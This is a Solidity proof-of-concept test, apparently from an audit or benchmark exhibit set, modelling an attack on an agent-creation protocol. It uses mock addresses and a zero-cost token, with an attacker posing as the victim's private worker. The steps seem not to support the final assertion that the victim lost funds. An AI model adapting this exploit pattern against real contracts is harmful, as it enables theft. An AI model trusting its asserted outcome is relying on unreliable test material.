// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        // Register watched addresses before any funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Admin configures a zero-cost payment token path
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Victim has tokens and approves protocol (normal setup)
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker registers a fake worker public key
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Victim selects attacker as private worker and creates agent with zero-cost token
        bytes32 pid = keccak256("zero-cost-project");
        uint256 victimBalBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            attacker,
            "serverURL",
            address(mockToken)
        );

        // Attacker abandons the request (does nothing)
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorkerAddr, attacker, "worker not attacker");
        assertEq(blueprint.getLatestDeploymentRequestID(victim), requestID, "request not latest");

        // Assert claimed harm: victim lost funds
        uint256 victimBalAfter = mockToken.balanceOf(victim);
        assertGt(victimBalBefore, victimBalAfter, "victim did not lose funds");
    }
}
